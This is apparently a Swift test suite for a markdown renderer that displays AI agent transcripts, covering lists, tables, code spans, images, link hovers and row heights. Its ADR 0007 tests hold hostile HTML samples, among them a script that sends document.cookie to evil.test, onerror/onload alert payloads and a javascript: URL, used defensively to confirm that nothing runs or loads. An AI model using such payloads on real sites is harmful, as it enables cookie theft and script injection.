import Foundation
import SwiftUI
import Testing
@testable import PercolatorUI

@Suite(.timeLimit(.minutes(1))) struct AgentMarkdownTests {
    private func blocks(_ text: String, imageScheme: String? = nil) -> [AgentMarkdownBlock] {
        AgentMarkdown.parse(text, imageScheme: imageScheme)
    }

    private func rows(_ text: String, imageScheme: String? = nil) throws -> [ProseRow] {
        let blocks = blocks(text, imageScheme: imageScheme)
        try #require(blocks.count == 1, "expected one prose block: \(blocks)")
        guard case .prose(let rows) = blocks[0] else { throw Failure("not prose: \(blocks[0])") }
        return rows
    }

    /// The text of `text`'s one prose row.
    private func prose(_ text: String) throws -> AttributedString {
        let rows = try rows(text)
        try #require(rows.count == 1, "expected one row: \(rows)")
        return rows[0].text
    }

    /// A prose block of one plain row.
    private func plainBlock(_ text: String) -> AgentMarkdownBlock { .prose([ProseRow(AttributedString(text))]) }

    private struct Failure: Error, CustomStringConvertible { let description: String; init(_ text: String) { description = text } }

    private func plain(_ text: AttributedString) -> String { String(text.characters) }

    /// The runs of `text` whose characters are exactly `part`.
    private func run(_ part: String, in text: AttributedString) throws -> AttributedString {
        let range = try #require(text.range(of: part), "no \"\(part)\" in \"\(plain(text))\"")
        return AttributedString(text[range])
    }

    // MARK: Blocks

    @Test func emptyAndBlankTextHaveNoBlocks() {
        #expect(blocks("").isEmpty)
        #expect(blocks("  \n\n \n").isEmpty)
    }

    /// Headings and paragraphs at one indent are one row: one `Text`, so a selection runs across them.
    @Test func consecutiveProseBlocksAreOneRunWithAGapBetween() throws {
        let text = try prose("# Title\n\nFirst para.\n\nSecond para.")
        #expect(plain(text) == "Title\n\nFirst para.\n\nSecond para.")
        // The gap lines are tagged with what they separate, sized when drawn (not a full body line).
        let gaps = text.runs.compactMap { run in run[GapKey.self].map { (plain(AttributedString(text[run.range])), $0) } }
        #expect(gaps.map(\.0) == ["\n", "\n"])
        #expect(gaps.map(\.1) == [.afterHeading, .paragraph])
    }

    @Test(arguments: [(1, "# H"), (2, "## H"), (3, "### H"), (6, "###### H")])
    func headingsCarryTheirLevel(level: Int, source: String) throws {
        let text = try prose(source)
        #expect(plain(text) == "H")
        #expect(text.runs.first?[HeadingKey.self] == level)
    }

    @Test func paragraphsDoNotCarryAHeadingLevel() throws {
        let text = try prose("Plain")
        #expect(text.runs.allSatisfy { $0[HeadingKey.self] == nil })
    }

    /// Each item is its own row: marker in a column, nested items indented by their parent's column (#555).
    @Test func unorderedListsAlternateBulletsByDepth() throws {
        let rows = try rows("- one\n- two\n  - nested\n    - deeper")
        let column = AgentMarkdown.bulletColumn
        #expect(rows.map { plain($0.text) } == ["one", "two", "nested", "deeper"])
        #expect(rows.map(\.marker) == ["•", "•", "◦", "•"])
        #expect(rows.map(\.leading) == [0, 0, column, 2 * column])
        #expect(rows.allSatisfy { $0.markerColumn == column && $0.quoteBar == nil })
        #expect(rows.map(\.gap) == [false, false, false, false])
    }

    @Test func orderedListsCountFromTheirStart() throws {
        #expect(try rows("3. three\n4. four").map(\.marker) == ["3.", "4."])
        #expect(try rows("1. a\n1. b\n1. c").map(\.marker) == ["1.", "2.", "3."])
    }

    /// The column fits the list's widest number, the same for every item, so their text lines up.
    @Test func anOrderedListsColumnFitsItsWidestMarker() throws {
        let short = try rows("1. a\n2. b")
        let long = try rows((1...10).map { "\($0). x" }.joined(separator: "\n"))
        #expect(Set(long.map(\.markerColumn)).count == 1)
        #expect(long[0].markerColumn == 3 * AgentMarkdown.markerCharWidth + AgentMarkdown.markerGap)
        #expect(short[0].markerColumn < long[0].markerColumn)
        #expect(short[0].markerColumn >= AgentMarkdown.bulletColumn)
    }

    @Test func taskListsShowTheirCheckboxes() throws {
        let rows = try rows("- [x] done\n- [ ] todo")
        #expect(rows.map(\.marker) == ["☑︎", "☐"])
        #expect(rows.map { plain($0.text) } == ["done", "todo"])
        #expect(rows.allSatisfy { $0.markerColumn == AgentMarkdown.taskColumn })
    }

    @Test func aListAfterAParagraphStartsOnItsOwnRowWithAGap() throws {
        let rows = try rows("Intro:\n\n- a\n- b")
        #expect(rows.map { plain($0.text) } == ["Intro:", "a", "b"])
        #expect(rows.map(\.marker) == [nil, "•", "•"])
        #expect(rows.map(\.gap) == [false, true, false])
    }

    /// An item's later paragraph is its own row under the item's text, with a gap above.
    @Test func aListItemsLaterParagraphSitsUnderItsText() throws {
        let rows = try rows("- first\n\n  more of first\n\n  and more\n- second")
        #expect(rows.map { plain($0.text) } == ["first", "more of first\n\nand more", "second"])
        #expect(rows.map(\.marker) == ["•", nil, "•"])
        #expect(rows[1].textX == rows[0].textX)
        #expect(rows.map(\.gap) == [false, true, false])
    }

    @Test func quotesGetABarAndSecondaryText() throws {
        let rows = try rows("> quoted *words*")
        try #require(rows.count == 1)
        let text = rows[0].text
        #expect(plain(text) == "quoted words")
        #expect(rows[0].quoteBar == 0)
        #expect(rows[0].textX == AgentMarkdown.quoteInset)
        #expect(try run("quoted ", in: text).runs.first?.foregroundColor == .secondary)
        #expect(try run("words", in: text).runs.first?.inlinePresentationIntent == .emphasized)
    }

    @Test func aQuotesLinesAndParagraphsAreOneRow() throws {
        #expect(plain(try prose("> one  \n> two")) == "one\ntwo")
        #expect(plain(try prose("> a\n>\n> b")) == "a\n\nb")
    }

    @Test func linksInQuotesKeepTheirColour() throws {
        let text = try prose("> see [the docs](https://example.com)")
        #expect(try run("the docs", in: text).runs.first?.foregroundColor == nil)
        #expect(try run("see ", in: text).runs.first?.foregroundColor == .secondary)
    }

    @Test func aQuotedListKeepsItsBar() throws {
        let rows = try rows("> - a\n> - b")
        #expect(rows.map(\.quoteBar) == [0, 0])
        #expect(rows.map(\.leading) == [AgentMarkdown.quoteInset, AgentMarkdown.quoteInset])
        #expect(rows.map(\.marker) == ["•", "•"])
    }

    /// A quote inside an item: its bar under the item's text; a quote inside a quote keeps the outer bar.
    @Test func nestedQuotesPlaceTheirBar() throws {
        let inItem = try rows("- item\n\n  > quoted")
        #expect(inItem[1].quoteBar == AgentMarkdown.bulletColumn)
        #expect(inItem[1].textX == AgentMarkdown.bulletColumn + AgentMarkdown.quoteInset)
        let inQuote = try rows("> outer\n>\n> > inner")
        #expect(inQuote.map(\.quoteBar) == [0, 0])
        #expect(inQuote.map(\.leading) == [AgentMarkdown.quoteInset, 2 * AgentMarkdown.quoteInset])
    }

    @Test func aRowTakesOnlyUnmarkedTextAtItsOwnPlace() {
        let plain = ProseRow(AttributedString("a"))
        #expect(plain.takes(ProseRow(AttributedString("b"))))
        #expect(!plain.takes(ProseRow(AttributedString("b"), marker: "•", markerColumn: 20)))
        #expect(!ProseRow(AttributedString("a"), marker: "•", markerColumn: 20).takes(plain))
        #expect(!plain.takes(ProseRow(AttributedString("b"), leading: 20)))
        #expect(!plain.takes(ProseRow(AttributedString("b"), quoteBar: 0)))
    }

    @Test func htmlBlocksShowAsText() throws {
        #expect(plain(try prose("<div>raw</div>")) == "<div>raw</div>")
    }

    /// ADR 0007: HTML never runs and never loads; it is plain text with no links.
    @Test(arguments: [
        "<script>fetch('https://evil.test/?d=' + document.cookie)</script>",
        "<img src=\"https://evil.test/p.png\" onerror=\"alert(1)\">",
        "<svg onload=\"alert(1)\"><image href=\"https://evil.test/i\"/></svg>",
        "<p align=\"center\"><img src=\"https://example.com/logo.png\"></p>",
        "<branch-name>",
    ])
    func hostileHTMLBlocksArePlainTextWithoutLinks(html: String) throws {
        let blocks = blocks(html, imageScheme: TranscriptFileLinks.scheme)
        try #require(blocks.count == 1)
        guard case .prose(let rows) = blocks[0] else { Issue.record("not prose: \(blocks[0])"); return }
        #expect(plain(rows[0].text) == html)
        #expect(rows[0].text.runs.allSatisfy { $0.link == nil })
    }

    @Test func inlineHTMLIsPlainTextWithoutLinks() throws {
        let text = try prose("a <img src=\"https://evil.test/p.png\"> b")
        #expect(plain(text) == "a <img src=\"https://evil.test/p.png\"> b")
        #expect(text.runs.allSatisfy { $0.link == nil })
    }

    @Test func fencedCodeIsItsOwnBlockWithoutTheTrailingNewline() {
        #expect(blocks("Before\n\n```swift\nlet a = 1\n```\n\nAfter") == [
            plainBlock("Before"),
            .code("let a = 1", language: "swift"),
            plainBlock("After"),
        ])
        #expect(blocks("```\nplain\n```") == [.code("plain", language: nil)])
    }

    /// The language is the info string's first word (CommonMark); swift-markdown hands over the whole info string.
    @Test func aFenceLanguageIsTheInfoStringsFirstWord() {
        #expect(blocks("```python filename=app.py\nx\n```") == [.code("x", language: "python")])
        #expect(blocks("```ts {1,3}\nx\n```") == [.code("x", language: "ts")])
    }

    @Test func aCodeBlockAtTheEndLeavesNoEmptyProse() {
        #expect(blocks("```\nx\n") == [.code("x", language: nil)])
    }

    @Test func rulesSplitProse() {
        #expect(blocks("a\n\n---\n\nb") == [plainBlock("a"), .rule, plainBlock("b")])
    }

    @Test func tablesAreTheirOwnBlock() throws {
        let text = """
            ## Context Usage

            | Category | Tokens |
            |:---------|-------:|
            | System prompt | 3.1k |
            | `Bash` tool | **12** |

            Free space: 140k
            """
        let blocks = blocks(text)
        try #require(blocks.count == 3)
        guard case .table(let table) = blocks[1] else { Issue.record("not a table: \(blocks[1])"); return }
        #expect(table.header.map(\.plainText) == ["Category", "Tokens"])
        #expect(table.rows.map { $0.map(\.plainText) } == [["System prompt", "3.1k"], ["Bash tool", "12"]])
        #expect(table.alignments == [.leading, .trailing])
        #expect(blocks[2] == plainBlock("Free space: 140k"))
    }

    @Test func tableCellsKeepInlineStylingWithCodeAsAnIntent() throws {
        guard case .table(let table) = try #require(blocks("| a |\n|---|\n| `code` and **bold** |\n").first) else {
            Issue.record("not a table"); return
        }
        let cell = try #require(table.rows.first?.first)
        #expect(cell.plainText == "code and bold")
        let intents = cell.text.runs.compactMap(\.inlinePresentationIntent)
        #expect(intents.contains(.code))
        #expect(intents.contains(.stronglyEmphasized))
    }

    @Test @MainActor func tableInlineCodeIsNeutralNotAccent() throws {
        guard case .table(let table) = try #require(blocks("| a |\n|---|\n| `x` y |\n").first) else {
            Issue.record("not a table"); return
        }
        let styled = MarkdownTableView.styled(try #require(table.rows.first?.first).text)
        let code = try run("x", in: styled)
        #expect(code.runs.first?.foregroundColor == .primary)
        #expect(code.runs.first?.backgroundColor == .primary.opacity(ChipRects.opacity))
        #expect(try run(" y", in: styled).runs.first?.backgroundColor == nil)
    }

    @Test func anEscapedPipeStaysInsideItsCell() throws {
        guard case .table(let table) = try #require(blocks("| a | b |\n|---|---|\n| x \\| y | z |\n").first) else {
            Issue.record("not a table"); return
        }
        #expect(table.rows.first?.map(\.plainText) == ["x | y", "z"])
    }

    @Test func shortRowsArePaddedToTheHeaderWidth() throws {
        guard case .table(let table) = try #require(blocks("| a | b | c |\n|---|---|---|\n| 1 |\n").first) else {
            Issue.record("not a table"); return
        }
        #expect(table.rows.first?.count == 3)
    }

    @Test func aTableInsideACodeFenceStaysCode() {
        #expect(blocks("```\n| a | b |\n|---|---|\n```\n") == [.code("| a | b |\n|---|---|", language: nil)])
    }

    @Test func aTableNestedInAListIsStillATable() throws {
        let blocks = blocks("- item\n\n  | a | b |\n  |---|---|\n  | 1 | 2 |\n")
        try #require(blocks.count == 2)
        guard case .table = blocks[1] else { Issue.record("not a table: \(blocks[1])"); return }
    }

    @Test(arguments: ["\r\n", "\r"])
    func crAndCRLFLineEndsParseLikeLF(newline: String) {
        let text = ["Intro", "", "| a |", "|---|", "| 1 |", "", "Outro"].joined(separator: newline)
        #expect(blocks(text) == blocks(text.replacingOccurrences(of: newline, with: "\n")))
    }

    // MARK: Inline

    @Test func inlineIntentsAndLinks() throws {
        let text = try prose("a *b* **c** ~~d~~ [e](https://example.com/x) ***f***")
        #expect(plain(text) == "a b c d e f")
        #expect(try run("b", in: text).runs.first?.inlinePresentationIntent == .emphasized)
        #expect(try run("c", in: text).runs.first?.inlinePresentationIntent == .stronglyEmphasized)
        #expect(try run("d", in: text).runs.first?.inlinePresentationIntent == .strikethrough)
        #expect(try run("e", in: text).runs.first?.link == URL(string: "https://example.com/x"))
        #expect(try run("f", in: text).runs.first?.inlinePresentationIntent == [.emphasized, .stronglyEmphasized])
        #expect(try run("a ", in: text).runs.first?.link == nil)
    }

    @Test func softBreaksAreSpacesAndHardBreaksNewlines() throws {
        #expect(plain(try prose("one\ntwo")) == "one two")
        #expect(plain(try prose("one  \ntwo")) == "one\ntwo")
    }

    @Test func codeSpansArePaddedWithThinSpacesAndTagged() throws {
        let text = try prose("run `swift build` now")
        #expect(plain(text) == "run \u{2009}swift build\u{2009} now")
        let code = try run("\u{2009}swift build\u{2009}", in: text)
        #expect(code.runs.allSatisfy { $0[InlineCodeKey.self] == true })
        #expect(code.runs.allSatisfy { $0.inlinePresentationIntent == nil })
        #expect(try run("run ", in: text).runs.allSatisfy { $0[InlineCodeKey.self] == nil })
    }

    @Test func aLinkedCodeSpanKeepsBothTheTagAndTheLink() throws {
        let code = try run("\u{2009}a.md\u{2009}", in: try prose("[`a.md`](percolator-file:a.md)"))
        #expect(code.runs.first?[InlineCodeKey.self] == true)
        #expect(code.runs.first?.link == URL(string: "percolator-file:a.md"))
    }

    // MARK: Remote images (ADR 0007: never fetched; a click opens the source)

    @Test func aRemoteImageWithinTextShowsItsAltTextAndHostLinkedToItsSource() throws {
        let text = try prose("See ![the shot](https://example.com/a.png) here")
        #expect(plain(text) == "See the shot (example.com) here")
        let label = try run("the shot (example.com)", in: text)
        #expect(label.runs.allSatisfy { $0.link == URL(string: "https://example.com/a.png") })
        #expect(try run("See ", in: text).runs.allSatisfy { $0.link == nil })
    }

    @Test func aParagraphThatIsOnlyARemoteImageIsALinkedLabelNotAnImageBlock() throws {
        let rows = try rows("![chart](http://evil.test/x.svg)", imageScheme: TranscriptFileLinks.scheme)
        #expect(plain(rows[0].text) == "chart (evil.test)")
        #expect(rows[0].text.runs.allSatisfy { $0.link == URL(string: "http://evil.test/x.svg") })
    }

    /// A percent-encoded control (here U+202E, right-to-left override) never reaches the label to spoof the host.
    @Test func aRemoteImagesHostLabelKeepsPercentEncoding() throws {
        let label = plain(try prose("![x](https://%E2%80%AEmoc.live/a.png)"))
        #expect(!label.unicodeScalars.contains("\u{202E}"))
    }

    @Test func aRemoteImageWithoutAltTextShowsItsHost() throws {
        #expect(plain(try prose("![](https://img.example.com/p.png)")) == "img.example.com")
    }

    @Test func aRemoteImageKeepsItsAltTextsEmphasis() throws {
        let label = try run("big", in: try prose("![*big*](https://example.com/a.png)"))
        #expect(label.runs.first?.inlinePresentationIntent == .emphasized)
        #expect(label.runs.first?.link == URL(string: "https://example.com/a.png"))
    }

    /// Badges: `[![alt](img)](target)` keeps the outer link and only its alt text, so a row of badges stays readable.
    @Test func aLinkedRemoteImageShowsOnlyItsAltTextUnderTheOuterLink() throws {
        let text = try prose("[![build](https://img.shields.io/b.svg)](https://ci.example.com)")
        #expect(plain(text) == "build")
        #expect(text.runs.allSatisfy { $0.link == URL(string: "https://ci.example.com") })
    }

    @Test(arguments: ["data:image/png;base64,AAAA", "a.png", "file:///etc/a.png", "javascript:alert(1)"])
    func nonRemoteImagesShowOnlyTheirAltText(source: String) throws {
        let text = try prose("See ![shot](\(source)) here")
        #expect(plain(text) == "See shot here")
        #expect(text.runs.allSatisfy { $0.link == nil })
    }

    @Test func aRemoteImageInAListOrQuoteIsALinkedLabel() throws {
        let item = try rows("- ![a](https://example.com/a.png)")[0].text
        #expect(plain(item) == "a (example.com)")
        let quoted = try rows("> ![q](https://example.com/q.png)")[0].text
        #expect(plain(quoted) == "q (example.com)")
        #expect(quoted.runs.allSatisfy { $0.link == URL(string: "https://example.com/q.png") })
    }

    // MARK: File images

    @Test func aParagraphThatIsOnlyAFileImageIsAnImageBlock() {
        let text = "Look:\n\n![shot](percolator-file:/tmp/a%20b.png)\n\nDone"
        #expect(blocks(text, imageScheme: TranscriptFileLinks.scheme) == [
            plainBlock("Look:"),
            .image(path: "/tmp/a b.png", caption: "shot"),
            plainBlock("Done"),
        ])
    }

    @Test func aFileImageIsProseWithoutTheScheme() throws {
        #expect(plain(try prose("![shot](percolator-file:a.png)")) == "shot")
    }

    @Test func otherImagesStayProse() throws {
        let blocks = blocks("![shot](https://example.com/a.png)", imageScheme: TranscriptFileLinks.scheme)
        try #require(blocks.count == 1)
        guard case .prose = blocks[0] else { Issue.record("not prose: \(blocks[0])"); return }
    }

    /// cmark makes consecutive image lines one paragraph: each still draws as a picture.
    @Test func fileImagesOnConsecutiveLinesAreEachAnImageBlock() {
        #expect(blocks("![before](percolator-file:a.png)\n![after](percolator-file:b.png)", imageScheme: TranscriptFileLinks.scheme) == [
            .image(path: "a.png", caption: "before"),
            .image(path: "b.png", caption: "after"),
        ])
    }

    /// A file image inside text splits it: the text before and after stays prose, in order.
    @Test func aFileImageWithinTextSplitsTheParagraph() throws {
        let blocks = blocks("Intro\n\nSee ![shot](percolator-file:a.png) for *details*", imageScheme: TranscriptFileLinks.scheme)
        try #require(blocks.count == 3)
        guard case .prose(let before) = blocks[0], case .prose(let after) = blocks[2], after.count == 1 else {
            Issue.record("\(blocks)"); return
        }
        #expect(before.map { plain($0.text) } == ["Intro\n\nSee"])
        #expect(blocks[1] == .image(path: "a.png", caption: "shot"))
        let afterText = after[0].text
        #expect(plain(afterText) == "for details")
        #expect(try run("details", in: afterText).runs.first?.inlinePresentationIntent == .emphasized)
    }

    @Test func codeNextToAFileImageKeepsItsPadding() throws {
        let blocks = blocks("![shot](percolator-file:a.png) `code`", imageScheme: TranscriptFileLinks.scheme)
        try #require(blocks.count == 2)
        guard case .prose(let after) = blocks[1] else { Issue.record("\(blocks)"); return }
        #expect(after.map { plain($0.text) } == ["\u{2009}code\u{2009}"])
    }

    @Test func aQuotedFileImageKeepsTheQuoteAroundIt() throws {
        let blocks = blocks("> look ![shot](percolator-file:a.png) here", imageScheme: TranscriptFileLinks.scheme)
        try #require(blocks.count == 3)
        guard case .prose(let before) = blocks[0], case .prose(let after) = blocks[2] else { Issue.record("\(blocks)"); return }
        #expect(before.map { plain($0.text) } == ["look"])
        #expect(after.map { plain($0.text) } == ["here"])
        #expect((before + after).allSatisfy { $0.quoteBar == 0 })
    }

    // MARK: Prose Text

    /// The `Text` is built from these parts: together they keep every character, in order, and say how to style each.
    @Test func prosePartsCoverTheRunAndCarryTheirTags() throws {
        let text = try prose("# T\n\nrun `x` and [l](https://a.b)")
        let parts = AgentMarkdown.parts(of: text)
        #expect(parts.map { plain($0.text) }.joined() == plain(text))
        #expect(parts.filter(\.code).map { plain($0.text) } == ["\u{2009}x\u{2009}"])
        #expect(parts.filter { $0.link != nil }.map { plain($0.text) } == ["l"])
        #expect(parts.compactMap(\.link) == [URL(string: "https://a.b")!])
        #expect(parts.compactMap(\.heading) == [1])
    }

    // MARK: Cache

    @Test func aParsedTextIsLookedUpWithoutParsingAgain() {
        let cache = MarkdownBlockCache(countLimit: 10)
        let first = cache.parse("Hello *there*", linkingFiles: false)
        #expect(cache.cached("Hello *there*", linkingFiles: false) == first)
        #expect(cache.parses == 1)
        _ = cache.parse("Hello *there*", linkingFiles: true)
        _ = cache.parse("Other", linkingFiles: false)
        #expect(cache.parses == 3)
        #expect(cache.cached("Hello *there*", linkingFiles: true) != nil)
    }
}

@Suite(.timeLimit(.minutes(1))) struct LinkHoverTests {
    private let first = URL(string: "https://example.com/a")!
    private let second = URL(string: "https://example.com/b")!
    private var links: [DrawnLink] {
        [DrawnLink(rect: CGRect(x: 10, y: 0, width: 40, height: 16), url: first),
         DrawnLink(rect: CGRect(x: 50, y: 0, width: 20, height: 16), url: second)]
    }

    @Test func overALinkThePointingHandOffItTheIBeamOnce() {
        var hover = LinkHover()
        #expect(hover.moved(to: CGPoint(x: 2, y: 5), links: links) == nil)
        #expect(hover.moved(to: CGPoint(x: 20, y: 5), links: links) == .pointingHand)
        #expect(hover.moved(to: CGPoint(x: 30, y: 5), links: links) == .pointingHand)
        #expect(hover.moved(to: CGPoint(x: 80, y: 5), links: links) == .iBeam)
        #expect(hover.moved(to: CGPoint(x: 90, y: 5), links: links) == nil)
    }

    @Test func leavingRestoresTheArrowOnlyFromALink() {
        var hover = LinkHover()
        #expect(hover.ended() == nil)
        _ = hover.moved(to: CGPoint(x: 20, y: 5), links: links)
        #expect(hover.ended() == .arrow)
        #expect(hover.ended() == nil)
    }

    /// The tooltip names the link under the pointer (#535): it follows the pointer from link to link and clears off them.
    @Test func theHoveredLinkFollowsThePointer() {
        var hover = LinkHover()
        #expect(hover.hovered == nil)
        _ = hover.moved(to: CGPoint(x: 20, y: 5), links: links)
        #expect(hover.hovered == first)
        _ = hover.moved(to: CGPoint(x: 55, y: 5), links: links)
        #expect(hover.hovered == second)
        _ = hover.moved(to: CGPoint(x: 90, y: 5), links: links)
        #expect(hover.hovered == nil)
        _ = hover.moved(to: CGPoint(x: 20, y: 5), links: links)
        _ = hover.ended()
        #expect(hover.hovered == nil)
    }

    /// The surface's bubble shows the link hovered last; a `Text` the pointer left (or that went away) clears only its own.
    @MainActor @Test func theSurfaceBubbleNamesTheLastHoveredLink() {
        let bubble = LinkHoverDestination()
        let one = LinkRectBox()
        let two = LinkRectBox()
        bubble.hover(first, by: one)
        #expect(bubble.destination == "https://example.com/a")
        bubble.hover(second, by: two)
        bubble.hover(nil, by: one)
        #expect(bubble.destination == "https://example.com/b")
        bubble.hover(nil, by: two)
        #expect(bubble.destination == nil)
        bubble.hover(URL(string: "https://аpple.com/")!, by: one)
        #expect(bubble.destination == "https://xn--pple-43d.com/")
    }

    /// The layer draws the bubble only while a link is hovered.
    @MainActor @Test func theBubbleLayerDrawsOnlyWhileALinkIsHovered() throws {
        let bubble = LinkHoverDestination()
        let reporter = LinkRectBox()
        func pixels() throws -> Int {
            let host = NSHostingView(rootView: LinkHoverBubbleLayer(hover: bubble).frame(width: 300, height: 80))
            host.frame = CGRect(x: 0, y: 0, width: 300, height: 80)
            host.layoutSubtreeIfNeeded()
            let rep = try #require(host.bitmapImageRepForCachingDisplay(in: host.bounds))
            host.cacheDisplay(in: host.bounds, to: rep)
            var count = 0
            for x in 0 ..< rep.pixelsWide { for y in 0 ..< rep.pixelsHigh where (rep.colorAt(x: x, y: y)?.alphaComponent ?? 0) > 0.1 { count += 1 } }
            return count
        }
        #expect(try pixels() == 0)
        bubble.hover(first, by: reporter)
        #expect(try pixels() > 100)
    }

    @Test func theTooltipShowsTheDestinationAFileLinkItsPath() {
        #expect(LinkDestination.text(forTranscriptLink: URL(string: "https://аpple.com/x")!) == "https://xn--pple-43d.com/x")
        #expect(LinkDestination.text(forTranscriptLink: URL(string: "percolator-file:docs/a%20b.md")!) == "docs/a%20b.md")
        #expect(LinkDestination.text(forTranscriptLink: URL(string: "mailto:a@b.c")!) == "mailto:a@b.c")
    }
}

@Suite(.timeLimit(.minutes(1))) struct ChipRectsTests {
    private func rect(_ x: Double, _ width: Double) -> CGRect { CGRect(x: x, y: 10, width: width, height: 16) }

    @Test func consecutiveChipRunsMergeIntoOneChip() {
        let line: [(CGRect, Bool)] = [(rect(0, 20), false), (rect(20, 2), true), (rect(22, 30), true), (rect(52, 2), true), (rect(54, 10), false)]
        #expect(ChipRects.merge(line) == [CGRect(x: 20, y: 9, width: 34, height: 18)])
    }

    @Test func separateSpansStaySeparate() {
        let line: [(CGRect, Bool)] = [(rect(0, 10), true), (rect(10, 5), false), (rect(15, 10), true)]
        #expect(ChipRects.merge(line) == [CGRect(x: 0, y: 9, width: 10, height: 18), CGRect(x: 15, y: 9, width: 10, height: 18)])
    }

    @Test func aLineWithoutCodeHasNoChips() {
        #expect(ChipRects.merge([(rect(0, 10), false)]).isEmpty)
        #expect(ChipRects.merge([]).isEmpty)
    }
}

@Suite(.timeLimit(.minutes(1))) @MainActor struct ProseRendererTests {
    private func height(_ view: some View) -> Double {
        let host = NSHostingView(rootView: view.frame(width: 700))
        host.layoutSubtreeIfNeeded()
        return host.fittingSize.height
    }

    /// One interpolated `Text` of a few hundred parts collapsed to an empty line (a 100-item list rendered 14 pt high).
    @Test(arguments: [10, 100, 400])
    func aLongProseRunLaysOutWhole(items: Int) throws {
        let text = (0..<items).map { "`item-\($0)` **plugin** \($0 * 37)" }.joined(separator: "  \n")
        let prose = try prose(text)
        #expect(AgentMarkdown.parts(of: prose).count >= items * 2)
        let expected = height(SwiftUI.Text(prose).font(TranscriptType.prose)
            .lineSpacing(TranscriptType.lineSpacing(bodySize: TranscriptType.defaultBodySize)).fixedSize(horizontal: false, vertical: true))
        let rendered = height(ProseText(prose: prose))
        #expect(abs(rendered - expected) <= expected * 0.05, "rendered \(rendered), plain attributed text \(expected)")
    }

    /// Pixels with any coverage in `view` drawn on a clear background.
    private func coveredPixels(_ view: some View) throws -> Int {
        let renderer = ImageRenderer(content: view.environment(\.colorScheme, .light))
        renderer.scale = 1
        let image = try #require(renderer.cgImage)
        let width = image.width, height = image.height
        var pixels = [UInt8](repeating: 0, count: width * height * 4)
        let drawn = pixels.withUnsafeMutableBytes { buffer -> Bool in
            guard let context = CGContext(
                data: buffer.baseAddress, width: width, height: height, bitsPerComponent: 8, bytesPerRow: width * 4,
                space: CGColorSpaceCreateDeviceRGB(), bitmapInfo: CGImageAlphaInfo.premultipliedLast.rawValue
            ) else { return false }
            context.draw(image, in: CGRect(x: 0, y: 0, width: width, height: height))
            return true
        }
        try #require(drawn)
        return stride(from: 3, to: pixels.count, by: 4).count { pixels[$0] > 0 }
    }

    private func prose(_ text: String) throws -> AttributedString {
        guard case .prose(let rows) = try #require(AgentMarkdown.parse(text, imageScheme: nil).first), rows.count == 1 else {
            throw CancellationError()
        }
        return rows[0].text
    }

    @Test func aChipIsDrawnBehindInlineCode() throws {
        let prose = try prose("aa `inline code` bb")
        let plain = try coveredPixels(AgentMarkdown.text(prose).font(TranscriptType.prose).fixedSize())
        let chipped = try coveredPixels(ProseText(prose: prose).fixedSize())
        // The chip fills the span's box (about 90 x 18 pt at scale 1); glyph coverage is the same in both.
        #expect(chipped - plain > 600, "plain \(plain), with chip \(chipped)")
    }

    @Test func theRendererRecordsWhereItDrewLinks() throws {
        let box = LinkRectBox()
        let prose = try prose("before [a link](https://example.com) after")
        _ = try coveredPixels(AgentMarkdown.text(prose).textRenderer(ProseRenderer(links: box)).fixedSize())
        let link = try #require(box.links.first)
        #expect(box.links.count == 1)
        #expect(link.url == URL(string: "https://example.com"))
        #expect(link.rect.minX > 20 && link.rect.width > 20 && link.rect.height > 10, "\(link.rect)")

        let none = LinkRectBox()
        none.links = [DrawnLink(rect: .zero, url: URL(string: "https://a.b")!)]
        _ = try coveredPixels(AgentMarkdown.text(try self.prose("no links")).textRenderer(ProseRenderer(links: none)).fixedSize())
        #expect(none.links.isEmpty)
    }

    /// Past `maxInterpolatedTexts` parts the `Text` nests interpolations: the chip tags still reach the renderer.
    @Test func chipsAreDrawnInANestedText() throws {
        let prose = try prose((0..<40).map { "`code \($0)` and" }.joined(separator: " "))
        try #require(AgentMarkdown.parts(of: prose).count > AgentMarkdown.maxInterpolatedTexts)
        let plain = try coveredPixels(AgentMarkdown.text(prose).font(TranscriptType.prose).frame(width: 600).fixedSize())
        let chipped = try coveredPixels(ProseText(prose: prose).frame(width: 600).fixedSize())
        #expect(chipped - plain > 40 * 400, "plain \(plain), with chips \(chipped)")
    }

    @Test func proseWithoutCodeDrawsNoChip() throws {
        let prose = try prose("aa *bb* [cc](https://a.b)")
        let plain = try coveredPixels(AgentMarkdown.text(prose).font(TranscriptType.prose).fixedSize())
        let rendered = try coveredPixels(ProseText(prose: prose).fixedSize())
        #expect(abs(rendered - plain) < 20, "plain \(plain), rendered \(rendered)")
    }
}

/// Prose of several lines or blocks, and fenced code, is estimated no taller than it renders: rows measured smaller than estimated near
/// the bottom pull a Jump to latest back up (`TranscriptTableBehaviourTests.newOutputDuringJumpToLatestDoesNotJitter`).
/// Not pinned here: a single line (3 pt over: `markdownLineHeight` includes line spacing).
@Suite(.timeLimit(.minutes(1))) @MainActor struct AgentMarkdownHeightTests {
    private func rendered(_ text: String, width: Double) -> Double {
        let host = NSHostingView(rootView: MarkdownBlock(text: text, isStreaming: false).frame(width: width))
        host.layoutSubtreeIfNeeded()
        return host.fittingSize.height
    }

    private static let samples = [
        "# H\n\npara",
        "- a\n- b\n  - c\n\n1. x\n2. y",
        "> quoted\n> more\n\nafter",
        "Intro:\n- a\n- b\n# Title\nText",
        "Wrapped source\nlines of one\nparagraph.\n\n- loose\n\n- list\n\n  later paragraph\n\nAfter.",
        "> a quote\n>\n> - quoted item\n\n- item\n\n  > quote in an item\n\n10. ten\n11. eleven",
        // Indented items wrap at a narrower width than the estimate assumes: they only grow taller.
        "- " + String(repeating: "Wrapped Item, Mixed WORDS 42; ", count: 14) + "\n  - " + String(repeating: "Nested Item OK ", count: 20)
            + "\n\nAfter.",
        // Fenced code (#558): lines at the code block's font, long lines scroll sideways instead of wrapping.
        "```swift\n" + (1...40).map { "let value\($0) = compute(\($0))" }.joined(separator: "\n") + "\n```",
        "Before:\n\n```\none\ntwo\n```\n\nBetween.\n\n~~~\n" + String(repeating: "wide ", count: 60) + "\n~~~\n\nAfter.",
        "- item\n\n  ```\n  nested\n  ```",
        "Intro.\n\n---\n\nAfter the rule.\n\n***\n\n# Heading",
    ]

    @Test func theEstimateIsNoTallerThanTheRenderedText() {
        let texts = Self.samples + [
            TranscriptRenderTests.paragraph(7),
            TranscriptScrollBenchmark.contextMessage(tables: true),
            TranscriptScrollBenchmark.contextMessage(tables: false),
        ]
        for text in texts {
            check(text)
        }
    }

    private func check(_ text: String) {
        let estimate = RowHeightEstimator.markdown(text, width: 700)
        let height = rendered(text, width: 700)
        #expect(estimate <= height, "estimate \(estimate) > rendered \(height) for \(text.prefix(30).debugDescription)")
    }
}

